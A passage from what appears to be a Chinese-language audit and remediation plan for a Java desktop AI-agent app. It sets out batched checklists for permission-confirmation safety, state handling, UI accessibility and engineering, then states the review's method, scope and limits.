- **不要为了通过优化而删除测试/跳过边界**：1458 个测试是资产，但需要把错误预期改掉；新行为要有更贴近生产接线（真实 SessionStore 往返、真实线程、真实路径）的回归，而不是新增只测静态文案的用例。

---

## 4. 建议排期（可直接当 checklist）

### 批次 0：写红的回归与最小急修（先做）

- [ ] 为 **B-03 Todo 恢复**、**B-02 改名落盘**、**B-01 截断 SSE**、**B-04 草稿隔离**、**B-05 工具卡状态**、**B-06 注册表并发** 各补一个生产接线/真实往返回归；修正现有固化错误语义的测试。
- [ ] 先修 B-03、B-02、A-06、B-06（局部改动小、确定性高）。
- [ ] 冻结危险配置语义：在 A-01/A-02/A-04/A-05 设计完成前，新版本不要把“跳过确认/命令白名单/空间外写”当推荐配置；发布说明明确当前边界。

### 批次 1：确认与执行安全（不先做会放大后续 UI 风险）

- [ ] A-01 权限状态/会话作用域/锁外交互（这是后续 C-01/C-07 权限 UI 的前提）。
- [ ] A-02 严格询问模式 + 包装命令解析 + MCP 风险分类；A-03 真实根边界；A-04 数据库边界；A-05 SSH host key/凭据。
- [ ] A-07 Excel 公式/单元格上限、A-08 SFTP 原子下载/覆盖检查。
- [ ] 每项配拒绝路径测试与“拒绝后无副作用”断言；记录安全基线到 ARCHITECTURE。

### 批次 2：状态与数据流

- [ ] B-04 草稿/提交接受状态（与 A-01 的按会话上下文共享 session id/状态模型）。
- [ ] B-05 事件 callId/status + 历史结果迁移 + B-09 子代理结构化结果。
- [ ] B-07 MCP 生命周期/写线程；B-08 取消代币/draining/停止后 compact；B-10 压缩参数/压后硬闸。
- [ ] B-11 工作空间元数据通知拆分/UI 去同步、B-12 Read 流式+路径锁、B-13 workspace 校验/CWD、B-14/B-15/B-16 小修。

### 批次 3：日常体验（可并行交付、UI 验证后才合并）

- [ ] C-01 确认卡键盘/安全焦点；C-02 独立 Stop + 简单队列/互补发送；C-03 键盘导航/焦点/可读名称。
- [ ] C-04 滚动所有权 + 回到底部；C-05 搜索 + 待处理状态 + 撤销删除；C-06/C-07 设置信息架构与模型快捷入口。
- [ ] C-08 阅读复用（代码复制/引用/文件链接/继续生成）；C-14 剪贴板/拖拽附件。
- [ ] 每项至少用当前的三档窗口截图 + 纯键盘路径 + FX 心跳验证；更新设计基线/实现对照。

### 批次 4：DSH 式信息减法与产品增强

- [ ] C-09 整轮过程折叠/显示档位；C-10 活动抽屉；C-11 主题/字号/减少动效；C-12 可折叠/自适应侧栏；C-13 窗口与列表细节。
- [ ] 第二优先产品探索（需独立设计/评估，不建议塞进修 bug 批次）：Plan 审阅产物卡与继续规划、Goal 持久状态/手动暂停恢复、跨会话任务队列与 Schedule。二者可参考 DSH，但不要用其 Web 实现方式照搬。

### 贯穿批次：工程化与交付

- [ ] D-01 会话持久化/图片独立/元数据索引；D-02 热路径移出 FX；D-03 缓存/共享资源（先基准后优化）；D-04 配置原子写与错误反馈；D-05 日志/诊断；D-06 重试退避；D-07 自举健壮性；D-08 测试超时/wrapper/CI/依赖治理；D-09 README/规范/归档清理。

### 完成定义（避免又变成旧清单）

1. 每个条目有对应 source-of-truth 回归（至少覆盖复现条件/拒绝路径）；修掉的条目在本文件勾选并写上 commit/日期/测试名，不靠口头“已优化”。
2. P0 安全条目须有“攻击/误操作被拒绝且无副作用”的测试，不只是 UI 隐藏按钮。
3. 涉及 UI 的条目须验证 960×640、1280×760、1560×960 或等效 DPI 档，以及纯键盘路径；动画/焦点改动检查低端机帧间隔和本机已有的软件渲染回退。
4. 所有文档改动同步 README/ARCHITECTURE/本清单状态；发布前 `mvn -o test`（和新增 CI）全绿 + jar 入口/体积/启动实测。

---

## 5. 方法、范围与限制

- **阅读范围**：`src/main/java` 约 185 个类、`src/test/java` 135 个类，重点逐文件复核 `core/agent`、`core/llm`、`core/context`、`core/tools`（含 db/ssh/excel/mcp）、`gui/session`、InputView/ChatView/MainWindow/ConfirmSheet/SettingsDialog/Theme、config/storage/bootstrap/pom；辅以全局 grep 对调用点/测试/常量做交叉核对。
- **运行验证**：只执行了离线 Maven 全量测试（不改源代码），没有启动 GUI 进程写入 `run/session`，没有连接真实数据库、MCP、SSH；所有安全“拒绝路径”与 UI 行为结论来自代码和已有测试/截图，不声称已执行一次真实攻击或真实人工可用性研究。
- **既有截图**：使用工作区原有、由当前 2026-12-26 代码生成的 `docs/ui-redesign/v4-baseline/` 1280×760 / 1560×960 / 872×560 截图作为现状观察；未把 v4 option A/B 和 `v4-options.html` 方案稿当已实现，也不对其优劣做结论。
- **DSH 证据**：运行时 `cordis_inspect` 的 Host Runtime 版本=`0.3.0-rc.5`；安装路径 `E:\javame\deepseekharness\resources\app.asar\dsh\node_modules\@deepseek-ai\dsh` 的 `package.json` version=`0.3.0-rc.5`；只读查看安装包随附 docs/包 README.zh.md 与本源码（按 ASAR-aware runtime 检索，未解包、未修改 profile/plugins）。对照的是桌面版安装的包说明，是否启用某实验插件不在结论内。
- **未覆盖**：未做真实外部网络的 TLS/代理行为、驱动兼容矩阵、长时间低端机 soak、完整视觉可用性（色盲/读屏实测）、跨平台（Linux/macOS）键盘差异、真实多实例压测；这些应在相应批次落地时补验证。未逐一重写旧文全部 61 条，旧文已修项请勿重复施工。
- **工作区保护**：本文只新增此文档。`git status` 中先前已有的未跟踪 v4 相关文档/图片未被改动，git 未暂存、未提交任何内容；审查时产生的 `target/audit` 临时检索脚本已清理，不进入交付。
